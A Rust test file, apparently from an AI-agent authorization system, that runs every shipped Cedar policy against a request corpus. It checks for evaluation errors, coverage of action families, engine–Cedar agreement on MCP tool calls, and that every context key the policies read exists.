/// (R21). Kept local so this test also runs against an engine without it.
fn without_nulls(v: &Value) -> Value {
    match v {
        Value::Array(items) => Value::Array(
            items
                .iter()
                .filter(|i| !i.is_null())
                .map(without_nulls)
                .collect(),
        ),
        Value::Object(map) => Value::Object(
            map.iter()
                .filter(|(_, m)| !m.is_null())
                .map(|(k, m)| (k.clone(), without_nulls(m)))
                .collect(),
        ),
        other => other.clone(),
    }
}

fn cedar_context(v: &Value) -> Context {
    if v.is_null() {
        return Context::empty();
    }
    Context::from_json_value(without_nulls(v), None)
        .unwrap_or_else(|e| panic!("representative context must build: {e}"))
}

/// First line of a policy's source, to name it in a failure.
fn headline(set: &PolicySet, id: &cedar_policy::PolicyId) -> String {
    let text = set.policy(id).map(ToString::to_string).unwrap_or_default();
    let flat: String = text.split_whitespace().collect::<Vec<_>>().join(" ");
    flat.chars().take(160).collect()
}

#[derive(Default)]
struct SweepStats {
    evaluations: usize,
    families: BTreeSet<&'static str>,
    /// policy name → forbid ids that were satisfied at least once.
    forbids_fired: BTreeMap<String, BTreeSet<String>>,
    allows: usize,
}

/// Run every shipped policy against every case; returns
/// `(forbid errors, permit errors, stats)`.
fn sweep() -> (Vec<String>, Vec<String>, SweepStats) {
    let authorizer = Authorizer::new();
    let cases = all_cases();
    let mut forbid_errors = Vec::new();
    let mut permit_errors = Vec::new();
    let mut stats = SweepStats::default();
    let principal = uid("Agentum::Agent", AGENT_ID);

    for shipped in shipped_policies() {
        let set = PolicySet::from_str(&shipped.text)
            .unwrap_or_else(|e| panic!("{} must parse: {e}", shipped.name));
        for c in &cases {
            let action = uid("Agentum::Action", &c.action);
            let resource = uid("Agentum::Resource", &c.resource);
            let entities = action_hierarchy_entities(&action)
                .unwrap_or_else(|e| panic!("action hierarchy for {}: {e}", c.action));
            let request = Request::new(
                principal.clone(),
                action,
                resource,
                cedar_context(&c.context),
                None,
            )
            .expect("request builds");
            let response = authorizer.is_authorized(&request, &set, &entities);
            stats.evaluations += 1;
            stats.families.insert(c.family);
            if response.decision() == Decision::Allow {
                stats.allows += 1;
            } else {
                for id in response.diagnostics().reason() {
                    stats
                        .forbids_fired
                        .entry(shipped.name.clone())
                        .or_default()
                        .insert(id.to_string());
                }
            }
            for err in response.diagnostics().errors() {
                let AuthorizationError::PolicyEvaluationError(e) = err;
                let id = e.policy_id();
                let line = format!(
                    "{} :: {id} [{}]\n      family={} action={}\n      error: {}",
                    shipped.name,
                    headline(&set, id),
                    c.family,
                    c.action,
                    e.inner()
                );
                match set.policy(id).map(cedar_policy::Policy::effect) {
                    Some(Effect::Permit) => permit_errors.push(line),
                    _ => forbid_errors.push(line),
                }
            }
        }
    }
    (forbid_errors, permit_errors, stats)
}

fn dedup(mut lines: Vec<String>) -> Vec<String> {
    lines.sort();
    lines.dedup();
    lines
}

// ─── Tests ───────────────────────────────────────────────────────────────────

/// The acceptance check: across every shipped policy and every action
/// family, no `forbid` reports an evaluation error.
#[test]
fn no_shipped_forbid_errors_on_any_action_family() {
    let (forbid_errors, _permit_errors, stats) = sweep();
    let forbid_errors = dedup(forbid_errors);
    assert!(
        forbid_errors.is_empty(),
        "{} shipped forbid(s) error during evaluation — each would now DENY the request \
         (forbid_error:<id>). Complete the plane's context or guard the read with `has`:\n  {}",
        forbid_errors.len(),
        forbid_errors.join("\n  ")
    );
    assert!(stats.evaluations > 1000, "sweep ran: {}", stats.evaluations);
}

/// A shipped `permit` that errors is skipped (fail closed) — not a bypass,
/// but it means a context is incomplete for a call the policy means to
/// allow. Shipped policies must not rely on it either.
#[test]
fn no_shipped_permit_errors_on_any_action_family() {
    let (_forbid_errors, permit_errors, _stats) = sweep();
    let permit_errors = dedup(permit_errors);
    assert!(
        permit_errors.is_empty(),
        "{} shipped permit(s) error during evaluation (skipped, so the call is denied):\n  {}",
        permit_errors.len(),
        permit_errors.join("\n  ")
    );
}

/// The sweep is not vacuous: every family is present, the corpus produced
/// all three shell request kinds and the remote channels, requests were
/// both allowed and denied, and the shipped forbids were actually reached.
#[test]
fn sweep_covers_every_family_and_reaches_the_forbids() {
    let cases = all_cases();
    let families: BTreeSet<&str> = cases.iter().map(|c| c.family).collect();
    for family in [
        "shell base",
        "shell exec",
        "shell unanalyzable",
        "non-shell tool",
        "MCP tool via LLM",
        "MCP request gate",
        "MCP request gate (null context)",
        "cloud gateway tool:",
        "cloud gateway http.*",
        "cloud MCP gateway",
        "central SDK evaluate (MCP)",
        "SDK tool with arguments",
        "R22 proxy",
        "R22 MCP",
    ] {
        assert!(families.contains(family), "family missing: {family}");
    }
    let actions: BTreeSet<&str> = cases.iter().map(|c| c.action.as_str()).collect();
    for prefix in [
        "tool:bash:@ssm:",
        "tool:bash:@ssh:",
        "tool:bash:aws:ssm:send-command",
        "tool:bash:kubectl:get",
        "tool:bash:@unanalyzable",
        "tool:Bash:curl",
    ] {
        assert!(
            actions.iter().any(|a| a.starts_with(prefix)),
            "the corpus produced no `{prefix}…` action; have: {actions:?}"
        );
    }

    let (_, _, stats) = sweep();
    assert!(stats.allows > 0, "some request must be allowed");
    let fired = |name: &str| {
        stats
            .forbids_fired
            .iter()
            .find(|(k, _)| k.ends_with(name))
            .map(|(_, v)| v.len())
            .unwrap_or(0)
    };
    // sre-agent.cedar: every one of its forbids is satisfied by some corpus
    // entry, so each condition was evaluated through to `true`.
    let sre_agent = shipped_policies()
        .into_iter()
        .find(|s| s.name.ends_with("sre-agent.cedar"))
        .expect("sre-agent.cedar is shipped");
    let set = PolicySet::from_str(&sre_agent.text).expect("parses");
    let all_forbids: BTreeSet<String> = set
        .policies()
        .filter(|p| p.effect() == Effect::Forbid)
        .map(|p| p.id().to_string())
        .collect();
    let fired_ids = stats
        .forbids_fired
        .get(&sre_agent.name)
        .cloned()
        .unwrap_or_default();
    let never: Vec<String> = all_forbids
        .difference(&fired_ids)
        .map(|id| {
            let pid = cedar_policy::PolicyId::new(id);
            format!("{id} [{}]", headline(&set, &pid))
        })
        .collect();
    eprintln!(
        "sweep: {} evaluations, {} allowed, {} families; sre-agent.cedar forbids satisfied: {}/{}",
        stats.evaluations,
        stats.allows,
        stats.families.len(),
        fired_ids.len(),
        all_forbids.len()
    );
    assert!(
        all_forbids.len() >= 10,
        "sre-agent.cedar forbids: {}",
        all_forbids.len()
    );
    assert!(
        never.is_empty(),
        "these sre-agent.cedar forbids are never satisfied by the corpus — add a command to \
         SHELL_CORPUS that triggers each, so its whole condition is evaluated:\n  {}",
        never.join("\n  ")
    );
    assert!(
        fired("endpoint_default.cedar") >= 1,
        "the endpoint default floor forbid must fire"
    );
    assert!(
        fired("render_endpoint_default_policy()") >= 1,
        "the rendered endpoint default floor forbid must fire"
    );
}

/// The same requests through the real engine: it never answers
/// `forbid_error:…` for a shipped policy.
#[test]
fn local_engine_never_reports_forbid_error_for_shipped_policies() {
    let cases = all_cases();
    let mut reached_cedar = 0usize;
    for shipped in shipped_policies() {
        let engine = LocalEngine::new();
        engine
            .load(&shipped.text, EnforcementBundle::default())
            .unwrap_or_else(|e| panic!("{} must load: {e}", shipped.name));
        for c in &cases {
            let r = engine.authorize_with_context(AGENT_ID, &c.action, &c.resource, &c.context);
            let reason = r.reason.clone().unwrap_or_default();
            assert!(
                !reason.starts_with("forbid_error:"),
                "{}: family={} action={} answered {reason}",
                shipped.name,
                c.family,
                c.action
            );
            assert!(
                !reason.starts_with("context construction error"),
                "{}: family={} action={}: {reason}",
                shipped.name,
                c.family,
                c.action
            );
            if r.decision == "allow" || r.deny_code.as_deref() == Some("deny_cedar_policy") {
                reached_cedar += 1;
            }
        }
    }
    assert!(
        reached_cedar > 1000,
        "requests reached Cedar: {reached_cedar}"
    );
}

/// The R22 MCP context names the server the resource identifies — its
/// registered name and URL from the bundle, whatever the dimensions say —
/// and an unknown server by empty strings. (Stated here independently of
/// the builder, which the differential below also uses.)
#[test]
fn r22_mcp_context_names_the_server_from_the_bundle() {
    let bundle = r22_bundle();
    for (resource, dims) in r22_mcp_requests() {
        let ctx = r22_mcp_context(&bundle, &resource, &dims);
        let expected = R22_SERVERS
            .iter()
            .find(|(_, sid, _)| resource.starts_with(&format!("mcp/{sid}/")))
            .map(|(name, _, _)| (*name).to_string())
            .unwrap_or_default();
        assert_eq!(ctx["mcp_server_name"], json!(expected), "{resource} {dims}");
        let url = if expected.is_empty() {
            String::new()
        } else {
            format!("https://{expected}.example/mcp")
        };
        assert_eq!(ctx["mcp_server_url"], json!(url), "{resource} {dims}");
        // The dimensions themselves are kept.
        if let Some(account) = dims.get("account") {
            assert_eq!(&ctx["account"], account);
        }
    }
}

/// R22 differential. The R22 proxy hands the engine an `mcp.tool.call` with
/// the request's identity dimensions and nothing else; the engine adds the
/// server facts from the bundle. For every generated rule (and every shipped
/// policy) the engine must answer exactly what Cedar answers on the complete
/// context, and never `forbid_error:…`.
///
/// This is the false deny the sweep missed at first: a generated "no tools
/// on server jira" rule reads `context.mcp_server_name`; without the server
/// facts it errored on every MCP call and denied tools on every server.
#[test]
fn r22_mcp_plane_answers_like_cedar_on_the_complete_context() {
    let authorizer = Authorizer::new();
    let bundle = r22_bundle();
    let principal = uid("Agentum::Agent", AGENT_ID);

    // One policy per generated rule (plus a permit-all, so a rule that does
    // not apply leaves the call allowed), then the role section and every
    // shipped policy as they are.
    let mut policies: Vec<(String, String)> = generated_rules()
        .into_iter()
        .map(|(label, rule)| {
            let text = compile(&DeclarativePolicySpec {
                agent_id: AGENT_ID.to_string(),
                rules: vec![rule],
                ..Default::default()
            })
            .unwrap_or_else(|e| panic!("{label} compiles: {e}"));
            (label, format!("{text}\n{DEFAULT_PERMIT}"))
        })
        .collect();
    policies.extend(shipped_policies().into_iter().map(|s| (s.name, s.text)));

    let mut mismatches = Vec::new();
    let (mut allowed, mut denied, mut compared) = (0usize, 0usize, 0usize);
    for (label, text) in &policies {
        let set = PolicySet::from_str(text).unwrap_or_else(|e| panic!("{label} must parse: {e}"));
        let engine = LocalEngine::new();
        engine
            .load(text, bundle.clone())
            .unwrap_or_else(|e| panic!("{label} must load: {e}"));
        for (resource, dims) in r22_mcp_requests() {
            let action = uid("Agentum::Action", "mcp.tool.call");
            let entities = action_hierarchy_entities(&action).expect("action hierarchy");
            let request = Request::new(
                principal.clone(),
                action,
                uid("Agentum::Resource", &resource),
                cedar_context(&r22_mcp_context(&bundle, &resource, &dims)),
                None,
            )
            .expect("request builds");
            let response = authorizer.is_authorized(&request, &set, &entities);
            let errors = response.diagnostics().errors().count();
            let expected = if response.decision() == Decision::Allow {
                "allow"
            } else {
                "deny"
            };

            let got = engine.authorize_with_context(AGENT_ID, "mcp.tool.call", &resource, &dims);
            let reason = got.reason.clone().unwrap_or_default();
            compared += 1;
            if got.decision == "allow" {
                allowed += 1;
            } else {
                denied += 1;
            }
            if errors > 0 || got.decision != expected || reason.starts_with("forbid_error:") {
                mismatches.push(format!(
                    "{label}\n      {resource} dims={dims}\n      Cedar on the complete context: \
                     {expected} ({errors} error(s)); engine: {} ({reason})",
                    got.decision
                ));
            }
        }
    }
    assert!(
        mismatches.is_empty(),
        "{} of {compared} R22 MCP decisions differ from Cedar on the complete context \
         (first 12):\n  {}",
        mismatches.len(),
        mismatches
            .iter()
            .take(12)
            .cloned()
            .collect::<Vec<_>>()
            .join("\n  ")
    );
    assert!(compared > 1000, "decisions compared: {compared}");
    assert!(
        allowed > 0 && denied > 0,
        "both outcomes occur: {allowed} allowed, {denied} denied"
    );
}

/// Static completeness: every `context.<path>` a shipped policy reads is a
/// key of the complete endpoint context (or sits under the open `opts`
/// record, which policies must test with `has`).
#[test]
fn every_context_path_a_shipped_policy_reads_exists_in_the_endpoint_context() {
    let args = json!({ "command": "ls" }).to_string();
    let (requests, _, _) = shell_requests("bash", &args);
    let exec = requests
        .into_iter()
        .map(|(r, _, _)| r)
        .find(|r| r.kind == ShellRequestKind::Exec)
        .expect("`ls` yields an exec request");
    let skeleton = with_mcp(exec.context, "", "", "", "", "");

    let mut missing = BTreeSet::new();
    let mut seen = 0usize;
    for shipped in shipped_policies()
        .into_iter()
        .filter(|s| s.endpoint_context)
    {
        for path in context_paths(&shipped.text) {
            seen += 1;
            if path.first().map(String::as_str) == Some("opts") {
                continue;
            }
            let mut node = &skeleton;
            for seg in &path {
                match node.get(seg) {
                    Some(next) => node = next,
                    None => {
                        missing.insert(format!("{}: context.{}", shipped.name, path.join(".")));
                        break;
                    }
                }
            }
        }
    }
    assert!(seen > 50, "context paths found in shipped policies: {seen}");
    assert!(
        missing.is_empty(),
        "shipped policies read context keys the endpoint context does not carry:\n  {}",
        missing.into_iter().collect::<Vec<_>>().join("\n  ")
    );
}

/// Every `context.a.b…` attribute path in Cedar source `text`, comments
/// skipped, a trailing method name (`.contains(` …) dropped.
fn context_paths(text: &str) -> Vec<Vec<String>> {
    const NEEDLE: &str = "context.";
    let mut out = Vec::new();
    for line in text.lines() {
        let code = line.split("//").next().unwrap_or("");
        let bytes = code.as_bytes();
        let mut from = 0;
        while let Some(pos) = code[from..].find(NEEDLE) {
            let start = from + pos;
            from = start + NEEDLE.len();
            // `context` must be a whole identifier.
            if start > 0 && (bytes[start - 1].is_ascii_alphanumeric() || bytes[start - 1] == b'_') {
                continue;
            }
            let rest = &code[from..];
            let len = rest
                .find(|ch: char| !(ch.is_ascii_alphanumeric() || ch == '_' || ch == '.'))
                .unwrap_or(rest.len());
            let mut segs: Vec<String> = rest[..len]
                .split('.')
                .filter(|s| !s.is_empty())
                .map(str::to_string)
                .collect();
            if rest[len..].starts_with('(') {
                segs.pop();
            }
            if !segs.is_empty() {
                out.push(segs);
            }
        }
    }
    out
}

/// Every `*.cedar` file in the shipped directories is in the sweep, and the
/// default permit swept here is the one central seeds.
#[test]
fn sweep_lists_every_shipped_cedar_file() {
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../..");
    let listed: BTreeSet<&str> = SHIPPED_FILES
        .iter()
        .chain(V3_FILES)
        .map(|(name, _)| *name)
        .collect();
    for (name, text) in V3_FILES {
        assert!(
            text.contains("context.arguments") || text.contains("context.flag_values"),
            "{name} is listed as a v3 file but reads no v3 fact: sweep it here instead"
        );
    }
    let templates: BTreeSet<&str> = SHIPPED_TEMPLATES.iter().map(|(name, _)| *name).collect();
    for dir in SHIPPED_DIRS {
        let entries = std::fs::read_dir(root.join(dir))
            .unwrap_or_else(|e| panic!("shipped policy directory {dir} must exist: {e}"));
        for entry in entries {
            let file = entry.expect("directory entry").file_name();
            let file = file.to_string_lossy();
            let rel = format!("{dir}/{file}");
            if file.ends_with(".cedar") {
                assert!(
                    listed.contains(rel.as_str()),
                    "{rel} is shipped but missing from SHIPPED_FILES in this sweep"
                );
            } else if file.ends_with(".cedar.tmpl") {
                assert!(
                    templates.contains(rel.as_str()),
                    "{rel} is shipped but missing from SHIPPED_TEMPLATES in this sweep"
                );
            }
        }
    }
    let sdk_routes = include_str!("../../agentum-api/src/routes/sdk.rs");
    assert!(
        sdk_routes.contains(
            "const DEFAULT_PERMIT_POLICY: &str = \"permit(principal, action, resource);\\n\";"
        ),
        "routes/sdk.rs DEFAULT_PERMIT_POLICY changed — update DEFAULT_PERMIT in this sweep"
    );
}
